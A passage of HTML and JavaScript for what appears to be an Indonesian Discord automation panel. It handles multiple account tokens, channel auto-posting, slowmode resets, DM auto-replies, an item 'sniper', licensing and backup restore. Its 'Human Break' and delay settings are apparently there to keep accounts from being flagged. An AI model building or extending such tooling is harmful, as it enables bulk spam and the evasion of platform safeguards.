      if(r.ok){firstLoad=true;refresh();muatStatusToken();isiDropdownTokenAktif();segarkanPesan();}
    }catch(e){
      tampilPopupModern(false,'Restore Gagal','Gagal membaca file dari penyimpanan HP.');
    }
    if(inp) inp.value='';
  };
  rd.readAsDataURL(f);
}

async function prosesUploadZipLangsung(inp){
  if(!inp||!inp.files||!inp.files[0])return;
  let f=inp.files[0];
  let szKb=Math.max(1,Math.round(f.size/1024));
  let pesanKonfirm='Pulihkan data dari file:\n📦 '+f.name+' ('+szKb+' KB)\n\n⚠️ Data konfigurasi, token, dan pesan saat ini akan ditimpa dengan isi backup. Lanjutkan restore?';
  if(typeof tanyaPopupModern==='function'){
    let setuju=await tanyaPopupModern('Konfirmasi Restore Backup', pesanKonfirm, 'Ya, Restore', '⚠️');
    if(!setuju){ inp.value=''; return; }
    jalankanRestoreZipFile(f, inp);
  } else {
    document.getElementById('pmIcon').innerText='⚠️';
    document.getElementById('pmTitle').innerText='Konfirmasi Restore Backup';
    document.getElementById('pmTitle').style.color='#fbbf24';
    document.getElementById('pmOk').style.display='none';
    document.getElementById('pmMsg').innerHTML=`<div style="text-align:left;font-size:13px;line-height:1.5;margin-bottom:14px">Pulihkan data dari file:<br>📦 <b>${escH(f.name)}</b> (${szKb} KB)<br><br><span style="color:#fca5a5">⚠️ Data konfigurasi, token, dan pesan saat ini akan ditimpa dengan isi backup. Lanjutkan restore?</span></div><div style="display:flex;gap:8px"><button id="btnSetujuRst" class="btn btn-go" style="flex:1;margin:0;padding:10px">✅ Ya, Restore</button><button id="btnBatalRst" class="btn btn-sec" style="flex:1;margin:0;padding:10px">Batal</button></div>`;
    document.getElementById('petongModal').style.display='flex';
    document.getElementById('btnSetujuRst').onclick=function(){ jalankanRestoreZipFile(f, inp); };
    document.getElementById('btnBatalRst').onclick=function(){ document.getElementById('petongModal').style.display='none'; document.getElementById('pmOk').style.display='block'; inp.value=''; };
  }
}

async function pilihBackupDariHpSmart(){
  try{
    let r = await api('/api/pilih_zip_android');
    if(r && r.ok && r.path){
      let szKb = r.size_kb || 1;
      let nm = r.nama || 'backup.zip';
      let pesanKonfirm = 'Pulihkan data dari file:\n📦 ' + nm + ' (' + szKb + ' KB)\n\n⚠️ Data konfigurasi, token, dan pesan saat ini akan ditimpa dengan isi backup. Lanjutkan restore?';
      let setuju = await tanyaPopupModern('Konfirmasi Restore Backup', pesanKonfirm, 'Ya, Restore', '⚠️');
      if(!setuju) return;
      eksekusiRestoreZip(r.path);
      return;
    }
    if(r && r.msg && r.msg.toLowerCase().includes('batal')){
      return;
    }
  }catch(e){}
  let inp = document.getElementById('inpZipRestoreDirect');
  if(inp) inp.click();
}

async function pulihBackup(){
  let ls=await api('/api/backup_list'), files=(ls&&ls.files)||[], m=document.getElementById('petongModal');
  document.getElementById('pmIcon').innerText='♻️';
  document.getElementById('pmTitle').innerText='Pilih File Backup (.ZIP)';
  document.getElementById('pmTitle').style.color='#fbbf24';
  let listHtml=files.length?files.map(f=>`<button class="btn btn-sec" style="text-align:left;padding:9px 11px;margin:5px 0;font-size:12px;border:1px solid #38bdf8" onclick="eksekusiRestoreZip('${f.path.replace(/'/g,"\\'")}')">📦 <b>${escH(f.nama)}</b><br><span style="color:#94a3b8;font-size:11px">Ukuran: ${escH(f.size)} • Ketuk untuk pulihkan</span></button>`).join(''):'<div style="color:#94a3b8;font-size:12px;padding:6px 0">Belum ada file backup .zip otomatis.</div>';
  let pickerBox=`<div style="margin-top:10px;padding-top:10px;border-top:1px dashed #334155"><input type="file" id="inpZipRestoreDirect" accept=".zip,application/zip,application/octet-stream,*/*" style="display:none" onchange="prosesUploadZipLangsung(this)"><button class="btn btn-go" style="margin:0;padding:11px;font-size:13px" onclick="pilihBackupDariHpSmart()">📂 Pilih File Backup (.ZIP) dari HP</button><div style="font-size:11px;color:#94a3b8;margin-top:7px;line-height:1.4">💡 Jika memilih lewat HP, gunakan pemilih <b>File / Unduhan</b> bawaan Android (bukan pengelola file pihak ketiga).</div></div>`;
  document.getElementById('pmMsg').innerHTML=`<div style="max-height:210px;overflow-y:auto;text-align:left">${listHtml}</div>${pickerBox}`;
  document.getElementById('pmCancel').style.display='block'; document.getElementById('pmOk').style.display='none'; m.style.display='flex';
}
function pilihZipDariHp(inp){
  if(!inp||!inp.files||!inp.files[0])return;
  let f=inp.files[0];
  let rd=new FileReader();
  rd.onload=async function(){
    document.getElementById('pmOk').style.display='block';
    tampilPopupModern(true,'Memulihkan Backup...','Mengunggah & memproses '+f.name+'...');
    let r=await api('/api/backup_restore',{zip_b64:rd.result,nama:f.name});
    tampilPopupModern(r.ok,r.ok?'Restore Berhasil':'Restore Gagal',r.msg);
    firstLoad=true;refresh();muatStatusToken();isiDropdownTokenAktif();segarkanPesan();
  };
  rd.readAsDataURL(f);
}
async function eksekusiRestoreZip(fp){
  if(!fp||!fp.trim())return;
  let namaFile = fp.trim().split('/').pop() || fp.trim();
  let pesanKonfirm = 'Pulihkan data dari file:\n📦 ' + namaFile + '\n\n⚠️ Data konfigurasi, token, dan pesan saat ini akan ditimpa dengan isi backup. Lanjutkan restore?';
  let setuju = await tanyaPopupModern('Konfirmasi Restore Backup', pesanKonfirm, 'Ya, Restore', '⚠️');
  if(!setuju) return;
  document.getElementById('pmOk').style.display='block';
  tampilPopupModern(true,'Memulihkan Backup...','Memproses ' + namaFile + '...');
  let r=await api('/api/backup_restore',{path:fp.trim()});
  tampilPopupModern(r.ok,r.ok?'Restore Berhasil':'Restore Gagal',r.msg);
  if(r.ok){firstLoad=true;refresh();muatStatusToken();isiDropdownTokenAktif();segarkanPesan();}
}
async function simpanCatcherFull(){let r=await api('/api/simpan_catcher_full',{catcher_aktif:document.getElementById('chkCatcherOn').checked,webhook:document.getElementById('whCatcherUrl').value,interval:document.getElementById('ivCatcher').value,token_filter:document.getElementById('tkCatcher').value,ar_aktif:document.getElementById('chkArOn').checked,ar_teks:document.getElementById('dmReplyTxt').value,ar_kw:document.getElementById('arKeywords').value,ar_cd:document.getElementById('arCooldown').value,rc_aktif:document.getElementById('chkRcOn').checked,rc_owner:document.getElementById('rcOwnerId').value});tampilPopupModern(r.ok,'Info',r.msg);refresh();}
async function tesWebhookCatcher(){let r=await api('/api/tes_webhook_catcher',{webhook:document.getElementById('whCatcherUrl').value});tampilPopupModern(r.ok,'Info',r.msg);}
async function toggleSniper(){let r=await api('/api/toggle_sniper');tampilPopupModern(r.ok,'Info',r.msg);let bs=document.getElementById('btnSniperRun');if(bs){bs.className=r.aktif?'btn btn-go':'btn btn-stop';bs.innerText=r.aktif?'🟢 [1] Live Radar Sniper: ON (Klik untuk Matikan)':'🔴 [1] Live Radar Sniper: OFF (Klik untuk Mulai)';}setBadge('bdSnip',!!r.aktif);refresh();}
async function muatSniper(){let r=await api('/api/watchlist_get');document.getElementById('boxWL').innerText=(r.watchlist||[]).map((x,i)=>`[${i+1}] ${x.item} <= ${x.max_wl} WL`).join('\n')||"Kosong.";document.getElementById('boxBL').innerText=(r.blacklist||[]).join(', ')||"Kosong.";}
async function tambahWL(){let r=await api('/api/watchlist_add',{item:document.getElementById('wlItem').value,harga:document.getElementById('wlHarga').value});tampilPopupModern(r.ok,'Info',r.msg);muatSniper();}
async function tambahBL(){let r=await api('/api/blacklist_add',{kata:document.getElementById('blKata').value});tampilPopupModern(r.ok,'Info',r.msg);muatSniper();}
async function hapusWLBL(){let r=await api('/api/watchlist_clear');tampilPopupModern(r.ok,'Info',r.msg);muatSniper();}
async function simpanSniperCfg(){let r=await api('/api/simpan_sniper_cfg',{token_sniper:document.getElementById('snToken').value,interval:document.getElementById('snInterval').value,webhook:document.getElementById('snWebhook').value,autocopy:document.getElementById('snAutoCopy').checked});tampilPopupModern(r.ok,'Info',r.msg);}
async function muatRadarLog(){let el=document.getElementById('boxRadarLog');if(!el)return;let r=await api('/api/radar_log');if(r.ok){el.innerText=r.log;el.scrollTop=el.scrollHeight;}}
async function simpanHB(){let r=await api('/api/simpan_hb',{min_p:document.getElementById('hbMinP').value,max_p:document.getElementById('hbMaxP').value,min_d:document.getElementById('hbMinD').value,max_d:document.getElementById('hbMaxD').value});tampilPopupModern(r.ok,'Info',r.msg);}
async function simpanAutofix(){let r=await api('/api/simpan_autofix',{max_baris:document.getElementById('fixMaxB').value,pemisah:document.getElementById('fixPem').value,simpan_file:document.getElementById('chkFixFile').checked});tampilPopupModern(r.ok,'Info',r.msg);}
async function setDefaultAman(){let ok=await tanyaPopupModern('Reset Default Aman', 'Terapkan setelan Prioritas Keamanan Akun (Delay 45d, Jeda Nemo +75m, Human Break 8-12 pesan, Alarm & Auto-Buka Layar ON)?', '🛡️ Terapkan Aman', '🛡️');if(!ok)return;let r=await api('/api/default_aman');tampilPopupModern(r.ok, 'Default Aman', r.msg);firstLoad=true;refresh();}


async function muatChipTkAuto(){
  if(!window._itemsTkCache || !window._itemsTkCache.length){
    try{let r=await api('/api/info_tokens');if(r&&r.items)window._itemsTkCache=r.items;}catch(e){}
  }
  if(window.renderChipTkAuto)renderChipTkAuto();
}
setTimeout(muatChipTkAuto, 400);

function renderChipTkAuto(){
  let sel=document.getElementById('tkFilter');if(!sel)return;
  let items=window._itemsTkCache||[];
  let cur=sel.value;
  let aktifCnt=items.filter(x=>x.aktif).length;
  let opts=`<option value="">🌐 Semua (${aktifCnt} Aktif)</option>`;
  opts+=items.map(x=>{
    let no=parseInt(x.no,10);
    let nm=String(x.ket||'').replace(/^AKTIF\s*/i,'').replace(/^MATI.*/i,'MATI').trim();
    return `<option value="${no}">${x.aktif?'🟢':'🔴'} #${String(no).padStart(2,'0')} ${escH(nm||('Token '+no))}</option>`;
  }).join('');
  opts+=`<option value="__manual__">✏️ Pilih Beberapa (cth: 1,2)</option>`;
  sel.innerHTML=opts;
  if(cur && Array.from(sel.options).some(o=>o.value===cur))sel.value=cur;
}
function onUbahDropdownTk(){
  let sel=document.getElementById('tkFilter');
  let man=document.getElementById('tkFilterManual');
  if(!sel||!man)return;
  if(sel.value==='__manual__'){
    man.style.display='block';
    sel.options[sel.selectedIndex].value=man.value.trim();
    man.focus();
  }else{
    man.style.display='none';
  }
}


async function terapkanJedaGlobal(){
  let inp=document.getElementById('jedaGlobalInput');
  let val=parseInt((inp?.value||'').trim(),10);
  if(isNaN(val)||val<1){
    tampilPopupModern(false,'Input Tidak Valid','Masukkan waktu jeda global minimal 1 detik.');
    return;
  }
  let ok=await tanyaPopupModern('Terapkan Jeda Global?','Atur waktu jeda seluruh channel sekaligus menjadi '+val+' detik? (Jeda antar-pesan tetap tidak berubah).\n\nPerubahan langsung berlaku seketika.','⚡ Ya, Terapkan','⏱️');
  if(!ok)return;
  let r=await api('/api/set_jeda_global',{waktu_jeda:val});
  if(r&&r.ok){
    window._waktuJedaGlobal=val;
    let bjg=document.getElementById('badgeJedaGlobal');if(bjg)bjg.innerText='Aktif: '+val+'d';
    let ji=document.getElementById('jedaInput');if(ji)ji.value=val;
    if(typeof muatIsiPesan==='function')muatIsiPesan();
    tampilPopupModern(true,'Jeda Global Diperbarui',r.msg||('Jeda global & seluruh channel berhasil disinkronkan ke '+val+' detik.'));
  }else{
    tampilPopupModern(false,'Gagal Menyimpan',(r&&r.msg)||'Gagal menyimpan jeda global.');
  }
}

async function toggleRun(){
  let btn = document.getElementById("btnRun");
  let isStop = btn && btn.innerText.includes("HENTIKAN");
  if(!isStop){
    let srvSel = (document.getElementById("srvFilter") || {}).value || "";
    let nemoOn = (document.getElementById("btnSrvNemo") || {}).innerText.includes("ON");
    let ihemoOn = (document.getElementById("btnSrvIhemo") || {}).innerText.includes("ON");
    if(srvSel === "01_" && !nemoOn){
      tampilPopupModern(false,"Peringatan Server","⚠️ Saklar Server Nemo sedang OFF!\nSilakan aktifkan tombol 'Nemo' terlebih dahulu.");
      return;
    }
    if(srvSel === "02_" && !ihemoOn){
      tampilPopupModern(false,"Peringatan Server","⚠️ Saklar Server iHemo sedang OFF!\nSilakan aktifkan tombol 'iHemo' terlebih dahulu.");
      return;
    }
    if(!srvSel && !nemoOn && !ihemoOn){
      tampilPopupModern(false,"Peringatan Server","⚠️ Semua server (Nemo & iHemo) sedang OFF!\nNyalakan minimal satu server sebelum memulai.");
      return;
    }
  }
  let br=document.getElementById('btnRun');
  let sedangJalan=br && br.classList.contains('btn-stop');
  let srvEl=document.getElementById('srvFilter');
  let srvNama=srvEl?srvEl.options[srvEl.selectedIndex].text:'Semua Server';
  let tkVal=(document.getElementById('tkFilter')?.value||'').trim()||'Semua Token Aktif';
  if(sedangJalan){
    let okStop=await tanyaPopupModern('Hentikan Auto-Post?', 'Proses pengiriman pesan otomatis akan dihentikan sementara. Lanjutkan?', '⏹ Ya, Hentikan', '🛑');
    if(!okStop)return;
  }else{
    let okStart=await tanyaPopupModern('Mulai Auto-Post?', 'Target Server: '+srvNama+'\nFilter Token: '+tkVal+'\n\nPastikan setelan keamanan akun sudah sesuai. Jalankan sekarang?', '▶ Ya, Mulai', '🚀');
    if(!okStart)return;
  }
  let lb=document.getElementById('logBox');
  if(lb)lb.innerText='⏳ Memproses Auto-Post...';
  let r=await api('/api/toggle_autopost',{server:srvEl?srvEl.value:'',tokens_filter:document.getElementById('tkFilter')?.value||''});
  if(!r.ok){
    tampilPopupModern(false, 'Gagal Auto-Post', r.msg||'Gagal menjalankan Auto-Post');
    if(lb)lb.innerText='❌ '+(r.msg||'Gagal');
  }else{
    tampilPopupModern(true, r.aktif?'Auto-Post Aktif':'Auto-Post Dihentikan', r.msg||'Berhasil');
    if(lb)lb.innerText=r.msg||'✅ Berhasil';
  }
  refresh();
}
async function resetJadwal(){
  let ok=await tanyaPopupModern('Peringatan Keamanan Akun', 'Reset jadwal akan menghapus sisa waktu tunggu semua channel sehingga siap dikirim ulang.\n\nGunakan hanya jika masa slowmode Discord sudah habis. Lanjutkan?', '⏱️ Ya, Reset Jadwal', '⏱️');
  if(!ok)return;
  let r=await api('/api/reset_jadwal');
  tampilPopupModern(r.ok, 'Reset Jadwal', r.msg);
  refresh();
}
async function togSrvPerm(s){let r=await api('/api/toggle_srv_permanen',{server:s});tampilPopupModern(r.ok,'Info',r.msg);cekSaklarSrv();}
async function cekSaklarSrv(){
  try{
    let r=await fetch('/api/status_saklar').then(x=>x.json());
    let bn=document.getElementById('btnSrvNemo'), bi=document.getElementById('btnSrvIhemo');
    if(bn){bn.className=r.nemo_aktif?'btn btn-go':'btn btn-stop';bn.innerText=r.nemo_aktif?'🟢 Nemo: ON':'🔴 Nemo: OFF';}
    if(bi){bi.className=r.ihemo_aktif?'btn btn-go':'btn btn-stop';bi.innerText=r.ihemo_aktif?'🟢 iHemo: ON':'🔴 iHemo: OFF';}
  }catch(e){}
}
async function kirimAktivasi(){let r=await api('/api/aktivasi',{token:document.getElementById('tknLisInput').value});if(r.ok){window._cekTemaNow=true;window._lisExpTriggered=false;}tampilPopupModern(r.ok,"Aktivasi Lisensi",r.ok?"Berhasil! Sisa: "+r.msg:r.msg);refresh();}
async function perpanjangVoucher(){let r=await api('/api/aktivasi',{token:document.getElementById('tknPerpanjang').value});tampilPopupModern(r.ok,"Perpanjang Lisensi",r.ok?"Diperpanjang! Sisa: "+r.msg:r.msg);refresh();}
function salinDev(){let el=document.getElementById('devIdBox');el.select();document.execCommand('copy');tampilPopupModern(true,"Device ID Disalin",el.value);}
async function hapusLogAuto(){let ok=await tanyaPopupModern('Hapus Log Aktivitas','Semua riwayat log aktivitas dan catatan channel gagal akan dihapus permanen. Lanjutkan?','🗑️ Ya, Hapus Log','🗑️');if(!ok)return;_modeGagal=false;if(typeof gagalText!=='undefined')gagalText='';let lb=document.getElementById('logBox');if(lb)lb.innerText='[READY] Log dibersihkan.';let r=await api('/api/hapus_log',{});tampilPopupModern(true,'Hapus Log',(r&&r.msg)||'Log berhasil dihapus!');if(typeof refresh==='function')refresh();}function tutupGagal(){_modeGagal=false;refresh();}function lihatGagal(){_modeGagal=true;let lb=document.getElementById("logBox");if(!lb)return;lb.innerHTML=`<div style="font-family:system-ui,sans-serif;background:#1e1b2e;border:1px solid #ef4444;border-radius:10px;padding:10px"><div style="display:flex;justify-content:space-between;align-items:center;margin-bottom:6px"><b style="color:#f87171;font-size:12px">⚠️ CATATAN CHANNEL GAGAL</b><button class="btn btn-sec" style="width:auto;padding:3px 9px;margin:0;font-size:11px" onclick="tutupGagal()">✖ Tutup</button></div><div style="white-space:pre-wrap;font-size:11px;color:#fecaca;line-height:1.45;min-height:110px">${gagalText||"Tidak ada catatan gagal."}</div></div>`;}
async function segarkanPesan(){
  const r=await fetch("/api/status_semua_pesan");const d=await r.json();if(!d.ok)return;let _rawP=d.files||{},_dedupP={},_seenK={};Object.keys(_rawP).sort().forEach(k=>{let nk=k.split("/").map(s=>{let m=s.match(/^(\d+)/);return m?m[1]:s.toLowerCase().replace(/[^a-z0-9]/g,"");}).join("/");let it=_rawP[k];if(!_seenK[nk]||(it.status!=="merah"&&_dedupP[_seenK[nk]].status==="merah")||(it.status===_dedupP[_seenK[nk]].status&&k.includes("・")&&!_seenK[nk].includes("・"))){if(_seenK[nk])delete _dedupP[_seenK[nk]];_seenK[nk]=k;_dedupP[k]=it;}});_stP=_dedupP;d.hijau=Object.values(_stP).filter(x=>x.status==="hijau").length;d.kuning=Object.values(_stP).filter(x=>x.status==="kuning").length;d.merah=Object.values(_stP).filter(x=>x.status==="merah").length;if(document.getElementById('statCh')&&typeof d.hijau==='number')document.getElementById('statCh').innerText=d.hijau;
  if(!_allFiles || !_allFiles.length){
    _allFiles = Object.keys(_stP).sort();
    if(document.getElementById("pilihSrv")) ubahSrvPesan();
  }
  const srvEl=document.getElementById("pilihSrv");if(!srvEl)return;
  let bar=document.getElementById("barPesan");
  if(!bar){bar=document.createElement("div");bar.id="barPesan";bar.style.cssText="font-size:12px;padding:7px;margin:6px 0;background:#0f172a;border:1px solid #334155;border-radius:6px;text-align:center;";srvEl.parentNode.insertBefore(bar,srvEl.previousElementSibling||srvEl);}
  bar.innerHTML=`<div style="margin-bottom:3px"><span style="color:#4ade80;font-weight:bold">🟢 Siap: ${d.hijau}</span> • <span style="color:#facc15;font-weight:bold">🟡 Pesan Kosong: ${d.kuning}</span> • <span style="color:#f87171;font-weight:bold">🔴 No ChID: ${d.merah}</span></div><div style="font-size:11px;color:#94a3b8">🟢 = Siap Kirim | 🟡 = ChID Terisi, Pesan Kosong | 🔴 = ChID Kosong</div>`;let sf=document.getElementById("pilihFile");if(sf){Array.from(sf.options).forEach(o=>{let st=(_stP[o.value]||{}).status||"merah";let ico=st==="hijau"?" 🟢":(st==="kuning"?" 🟡":" 🔴");o.text=labelFileCh(o.value)+ico;});}let sk=document.getElementById("pilihKat"),srv=document.getElementById("pilihSrv");if(sk&&srv&&sk.options.length&&sk.options[0].value==="__UMUM__"){let jH=_allFiles.filter(f=>f.startsWith(srv.value)&&(_stP[f]||{}).status==="hijau").length;sk.options[0].text=`📌 Umum / Utama (${jH} Siap)`;if(sk.value==="__UMUM__")ubahKatPesan();}
}
window._cekTemaNow=true;setInterval(()=>{window._cekTemaNow=true;},300000);setInterval(refresh, 800); setInterval(()=>{
  let now=Date.now();
  if(window._lisExpTs && window._lisExpTs>0){
    let _sisaL=Math.max(0,Math.floor(window._lisExpTs-(now/1000)));
    let _d=Math.floor(_sisaL/86400),_h=Math.floor((_sisaL%86400)/3600),_m=Math.floor((_sisaL%3600)/60),_sc=_sisaL%60;
    let _sb=document.getElementById('sewaBadge');
    if(_sb)_sb.innerText=`${_d}H ${_h}J ${_m}M ${_sc}D`;
    if(_sisaL<=0 && !window._lisExpTriggered){window._lisExpTriggered=true;refresh();}
  }
  let el=document.getElementById('logJedaStatus');
  if(el&&window._jedaEndTs){
    let s=Math.max(0,Math.ceil((window._jedaEndTs-now)/1000));
    let t=[Math.floor(s/3600),Math.floor((s%3600)/60),s%60].map(v=>String(v).padStart(2,'0')).join(':');
    el.innerText=s>0?`⏳ ${window._jedaLbl} (${t})...`:'⏳ Mempersiapkan pengiriman berikutnya...';
  }
  document.querySelectorAll('.cd-item').forEach(cd=>{
    let end=parseInt(cd.getAttribute('data-end')||'0',10);
    if(end>0){
      let s=Math.max(0,Math.ceil((end-now)/1000));
      cd.innerText=[Math.floor(s/3600),Math.floor((s%3600)/60),s%60].map(v=>String(v).padStart(2,'0')).join(':');
    }
  });
}, 1000); refresh(); cekSaklarSrv();
</script><div class="nav-bar"><button class="nav-btn active" onclick="ft('post',this)"><span>🚀</span><span>Auto</span></button><button class="nav-btn" onclick="ft('pesan',this)"><span>📝</span><span>Pesan</span></button><button class="nav-btn" onclick="ft('guard',this)"><span>🛡️</span><span>Guard</span></button><button class="nav-btn" onclick="ft('sniper',this)"><span>🎯</span><span>Sniper</span></button><button class="nav-btn" onclick="ft('alat',this)"><span>⚙️</span><span>Alat</span></button><button class="nav-btn" onclick="bukaDonasi(this)"><span>💝</span><span>Donasi</span></button></div><div style="padding:0 12px"><a href="/api/download_panduan" download style="text-decoration:none"><button class="btn btn-sec" style="color:#38bdf8">📥 Download Panduan (.txt)</button></a></div><script>const tm={post:["[1]","[4]"],pesan:["[2]","[3]","[18]"],guard:["[5]","[6]","[7]","[8]","[13]","[14]","[15]","[16]","[19]","[20]"],sniper:["[9]","[12]"],alat:["[10]","[11]"]};function bukaDonasi(e){history.replaceState(null,"","/");document.querySelectorAll(".nav-btn").forEach(b=>b.classList.remove("active"));if(e)e.classList.add("active");bukaSub("mDonasi");}function ft(t,e){history.replaceState(null,"","/");bukaSub("m0");document.querySelectorAll(".nav-btn").forEach(b=>b.classList.remove("active"));if(e)e.classList.add("active");document.querySelectorAll("#m0 .m-item").forEach(b=>{let n=b.querySelector(".m-no")?.innerText?.trim();b.style.display=(tm[t]||[]).includes(n)?"flex":"none";});window._activeTab=t;let vw=document.getElementById("temaVideoWrap"),vt=document.getElementById("vidTema");if(vw)vw.style.display=(t==="post"&&_curVid)?"block":"none";if(vt){if(t!=="post"){if(!vt.paused)vt.pause();if(window._resumeBgmFromVid)window._resumeBgmFromVid();}else if(_curVid){if(!vt.muted&&vt.volume>0&&window._pauseBgmForVid)window._pauseBgmForVid();if(vt.paused)vt.play().catch(function(){});}}}window.onload=()=>ft("post",document.querySelector(".nav-btn"));</script><script>window.petongHandleBack=function(){var pm=document.getElementById("petongModal");if(pm&&pm.style.display==="flex"){tutupPopupModern(false);return true;}var s=document.querySelector(".sub.act");if(s&&s.id!=="m0"){bukaSub("m0");return true;}if(window._activeTab&&window._activeTab!=="post"){ft("post",document.querySelector(".nav-btn"));return true;}return false;};</script>
<style>#temaFxLayer, #temaFxLayer *, .snowflake{pointer-events:none!important}</style>
<script>
(function(){
  var on = localStorage.getItem("petong_bgm") !== "0";
  var au = null;
  var _curBgmUrl = null;
  function videoSedangBersuara(){
    var vw = document.getElementById("temaVideoWrap");
    var v = document.getElementById("vidTema");
    var diTabPost = (!window._activeTab || window._activeTab === "post");
    var subUtama = document.getElementById("m0");
    var diMenuUtama = (!subUtama || subUtama.classList.contains("act"));
    return !!(vw && vw.style.display !== "none" && diTabPost && diMenuUtama && v && !v.paused && !v.muted && v.volume > 0);
  }
  window._pauseBgmDanVideoMenu = function(){
    if(au && !au.paused) try{ au.pause(); }catch(e){}
    var v = document.getElementById('vidTema');
    if(v && !v.paused) try{ v.pause(); }catch(e){}
  };
  function jagaAudio(){
    var a = getAu(), ls = document.getElementById('layarLisensi');
    if(window._IS_MAINT_MODE || (ls && ls.style.display !== 'none')){
      window._pauseBgmDanVideoMenu(); return;
    }
    if(videoSedangBersuara()){
      if(!a.paused) a.pause();
    }else{
      if(on && a.paused && a.src) a.play().catch(function(){});
      if(!on && !a.paused) a.pause();
    }
  }
  window._pauseBgmForVid = function(){ if(au && !au.paused) au.pause(); };
  window._resumeBgmFromVid = function(){ setTimeout(jagaAudio, 80); };
  function muatAudioBgm(){
    var a = getAu();
    fetch("/api/tema_bgm?t=" + Date.now()).then(function(r){ return r.ok ? r.blob() : null; }).then(function(b){
      if(b && b.size > 1000){
        if(a.src && a.src.startsWith("blob:")) URL.revokeObjectURL(a.src);
        a.src = URL.createObjectURL(b);
        jagaAudio();
      }
    }).catch(function(){});
  }
  function getAu(){
    if(!au){
      au = document.createElement("audio");
      au.loop = true;
      document.body.appendChild(au);
    }
    return au;
  }
  window._syncBgmFromStatus = function(u){
    u = (u || "").trim();
    if(_curBgmUrl !== u){
      _curBgmUrl = u;
      if(u){ muatAudioBgm(); }
      else if(au){ au.pause(); au.removeAttribute("src"); }
    }
  };
  function syncBgm(){
    var bd = document.getElementById("bdBgm");
    if(bd){ bd.innerText = on ? "ON" : "OFF"; bd.className = "m-st " + (on ? "st-on" : "st-off"); }
  }
  window.toggleBgm = function(){
    on = !on;
    localStorage.setItem("petong_bgm", on ? "1" : "0");
    jagaAudio();
    syncBgm();
  };
  document.addEventListener("pointerdown", function(){
    setTimeout(jagaAudio, 120);
  }, {passive:true});
  document.addEventListener("visibilitychange", function(){
    var v = document.getElementById("vidTema");
    if(document.hidden){
      if(v && !v.paused) v.pause();
      if(au && !au.paused) au.pause();
    }else{
      if(v && v.paused && (!window._activeTab || window._activeTab === "post")) v.play().catch(function(){});
      setTimeout(jagaAudio, 150);
    }
  });
  setInterval(jagaAudio, 400);
  if(on) getAu();
  syncBgm();
})();
</script>

<style>
#ptSelOverlay{display:none;position:fixed;inset:0;background:rgba(2,6,23,.82);backdrop-filter:blur(4px);z-index:99998;align-items:center;justify-content:center;padding:16px}
#ptSelBox{width:100%;max-width:480px;max-height:76vh;background:linear-gradient(180deg,#1e293b,#0f172a);border:1px solid #334155;border-radius:18px;display:flex;flex-direction:column;overflow:hidden;box-shadow:0 20px 45px rgba(0,0,0,.65);animation:ptSlideUp .18s ease}
@keyframes ptSlideUp{from{transform:translateY(24px);opacity:0}to{transform:translateY(0);opacity:1}}
#ptSelHead{padding:12px 14px;border-bottom:1px solid #1e293b;display:flex;gap:8px;align-items:center;justify-content:flex-end}
#ptSelSearch{flex:1;background:#020617;color:#f8fafc;border:1px solid #334155;border-radius:10px;padding:9px 12px;font-size:13px;outline:none}
#ptSelClose{background:#334155;color:#f8fafc;border:none;border-radius:10px;padding:8px 12px;font-weight:700;font-size:13px}
#ptSelList{overflow-y:auto;padding:6px 8px;display:flex;flex-direction:column;gap:5px}
.ptSelItem{padding:11px 13px;border-radius:11px;background:rgba(15,23,42,.7);border:1px solid transparent;color:#e2e8f0;font-size:13.5px;display:flex;justify-content:space-between;align-items:center;cursor:pointer;transition:.12s}
.ptSelItem.active{background:rgba(56,189,248,.16);border-color:#38bdf8;color:#38bdf8;font-weight:700}
</style>
<div id="ptSelOverlay" onclick="if(event.target===this)tutupPtSel()">
  <div id="ptSelBox">
    <div id="ptSelHead">
      <input id="ptSelSearch" type="text" placeholder="🔍 Cari pilihan..." oninput="filterPtSel()">
      <button id="ptSelClose" onclick="tutupPtSel()">✕</button>
    </div>
    <div id="ptSelList"></div>
  </div>
</div>
<script>
let _activeSelEl = null;
function bukaPtSel(sel){
  _activeSelEl = sel;
  let ov = document.getElementById("ptSelOverlay");
  let sr = document.getElementById("ptSelSearch");
  sr.value = "";
  sr.style.display = sel.options.length > 6 ? "block" : "none";
  renderPtSel("");
  ov.style.display = "flex";
  
}
function tutupPtSel(){
  document.getElementById("ptSelOverlay").style.display = "none";
  _activeSelEl = null;
}
function filterPtSel(){
  renderPtSel(document.getElementById("ptSelSearch").value.toLowerCase());
}
function renderPtSel(q){
  if(!_activeSelEl) return;
  let list = document.getElementById("ptSelList"), html = "";
  for(let i=0; i<_activeSelEl.options.length; i++){
    let opt = _activeSelEl.options[i];
    if(q && !opt.text.toLowerCase().includes(q)) continue;
    let isAct = (_activeSelEl.selectedIndex === i), raw = opt.text || "";
    let title = raw, badge = "", bg = "rgba(148,163,184,.14)", col = "#cbd5e1", bdr = "rgba(148,163,184,.3)";
    let m1 = raw.match(/^(.*?)\s*(🔴|🟢|🟡)\s*\[(.*?)\]\s*$/);
    let m2 = raw.match(/^(.*?)\s*\((✅|❌|⚠️)\s*(.*?)\)\s*$/);
    if(m1 || m2){
      let m = m1 || m2;
      title = m[1].trim(); badge = m[2] + " " + m[3];
      if(m[2]==="🟢"||m[2]==="✅"){ bg="rgba(16,185,129,.15)"; col="#34d399"; bdr="rgba(16,185,129,.4)"; }
      else if(m[2]==="🟡"||m[2]==="⚠️"){ bg="rgba(245,158,11,.15)"; col="#fbbf24"; bdr="rgba(245,158,11,.4)"; }
      else { bg="rgba(239,68,68,.15)"; col="#f87171"; bdr="rgba(239,68,68,.4)"; }
    }
    let bHtml = badge ? `<span style="font-size:10.5px;font-weight:700;padding:3px 8px;border-radius:99px;background:${bg};color:${col};border:1px solid ${bdr};white-space:nowrap;flex-shrink:0">${badge}</span>` : "";
    let cHtml = isAct ? `<span style="color:#38bdf8;font-weight:900;margin-left:4px">✔</span>` : "";
    html += `<div class="ptSelItem ${isAct?"active":""}" onclick="pilihPtSel(${i})" style="gap:10px"><span style="overflow:hidden;text-overflow:ellipsis;white-space:nowrap;flex:1">${title}</span><span style="display:flex;align-items:center;gap:6px;flex-shrink:0">${bHtml}${cHtml}</span></div>`;
  }
  list.innerHTML = html || `<div style="padding:16px;text-align:center;color:#94a3b8;font-size:13px">Tidak ada pilihan yang cocok</div>`;
}
function pilihPtSel(idx){
  if(!_activeSelEl) return;
  _activeSelEl.selectedIndex = idx;
  _activeSelEl.dispatchEvent(new Event("change", {bubbles:true}));
  tutupPtSel();
}
document.addEventListener("mousedown", function(e){
  let sel = e.target.closest("select");
  if(sel && !sel.disabled){
    e.preventDefault();
    bukaPtSel(sel);
  }
}, true);
</script>

